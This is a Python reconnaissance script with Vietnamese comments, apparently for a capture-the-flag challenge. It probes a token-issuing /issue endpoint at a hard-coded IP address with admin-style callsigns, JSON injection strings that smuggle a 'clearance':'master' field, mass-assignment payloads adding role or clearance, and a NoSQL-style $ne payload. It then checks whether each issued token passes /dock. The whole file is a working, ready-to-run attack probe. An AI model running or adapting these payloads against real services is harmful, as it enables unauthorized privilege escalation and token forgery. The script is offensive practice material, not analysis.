"""
Recon /issue: thử nhiều callsign khác nhau, xem các field
(clearance, dock, manifest, role, sector) có thay đổi theo
callsign hay không -- và quan trọng nhất: token sinh ra có
PASS được /dock hay không (để biết server có tự ký hộ field
nguy hiểm nếu ta yêu cầu đúng cách).
"""

import requests
import json

URL = "http://162.243.101.55:5000"

CALLSIGNS_TO_TRY = [
    "guest",
    "admin",
    "Admin",
    "ADMIN",
    "master",
    "root",
    "jedi",
    "jedi_master",
    "yoda",
    "obi-wan",
    "darth_vader",
    "system",
    "clearance=master",          # thử injection kiểu key=value
    "guest','clearance':'master", # thử injection JSON
    "guest\",\"clearance\":\"master", # thử injection JSON khác kiểu escape
    "",                          # callsign rỗng
    "a" * 200,                   # callsign rất dài
]


def try_issue(callsign):
    try:
        r = requests.post(f"{URL}/issue", json={"callsign": callsign}, timeout=10)
    except Exception as ex:
        print(f"[callsign={callsign!r}] LỖI REQUEST: {ex}")
        return

    print(f"[callsign={callsign!r}] [HTTP {r.status_code}]")
    try:
        data = r.json()
    except Exception:
        print(f"    Raw (không phải JSON): {r.text[:200]}")
        return

    token = data.get("token")
    if not token or "." not in token:
        print(f"    Response JSON: {json.dumps(data, ensure_ascii=False)[:300]}")
        return

    import base64
    msg_b64 = token.split(".", 1)[0]
    pad = "=" * (-len(msg_b64) % 4)
    try:
        msg_raw = base64.urlsafe_b64decode(msg_b64 + pad)
        msg_json = json.loads(msg_raw)
        print(f"    Message JSON: {json.dumps(msg_json, ensure_ascii=False)}")
    except Exception as ex:
        print(f"    Không decode được message: {ex}")
        return

    # Thử dùng CHÍNH token này (chữ ký thật, không forge) gọi /dock xem có pass không,
    # và quan trọng: thử xem server có chấp nhận quyền cao hơn không
    try:
        r_dock = requests.post(f"{URL}/dock", json={"token": token}, timeout=10)
        print(f"    /dock với token thật: [HTTP {r_dock.status_code}] {r_dock.text[:200]}")
    except Exception as ex:
        print(f"    Lỗi gọi /dock: {ex}")


def main():
    print("=" * 70)
    print("RECON: thử nhiều callsign khác nhau ở /issue")
    print("=" * 70)
    for c in CALLSIGNS_TO_TRY:
        try_issue(c)
        print()

    print("=" * 70)
    print("RECON BỔ SUNG: thử callsign dạng object/number thay vì string")
    print("=" * 70)
    weird_payloads = [
        {"callsign": "admin", "clearance": "master"},
        {"callsign": "admin", "role": "master"},
        {"callsign": {"$ne": None}},   # NoSQL-injection-style thử cho vui (thường vô hại với JSON thường)
        {"callsign": ["admin"]},
        {"callsign": None},
        {"callsign": 12345},
        {},  # thiếu callsign hoàn toàn
    ]
    for p in weird_payloads:
        try:
            r = requests.post(f"{URL}/issue", json=p, timeout=10)
            print(f"[payload={p}] [HTTP {r.status_code}] {r.text[:300]}")
        except Exception as ex:
            print(f"[payload={p}] LỖI: {ex}")
        print()


if __name__ == "__main__":
    main()
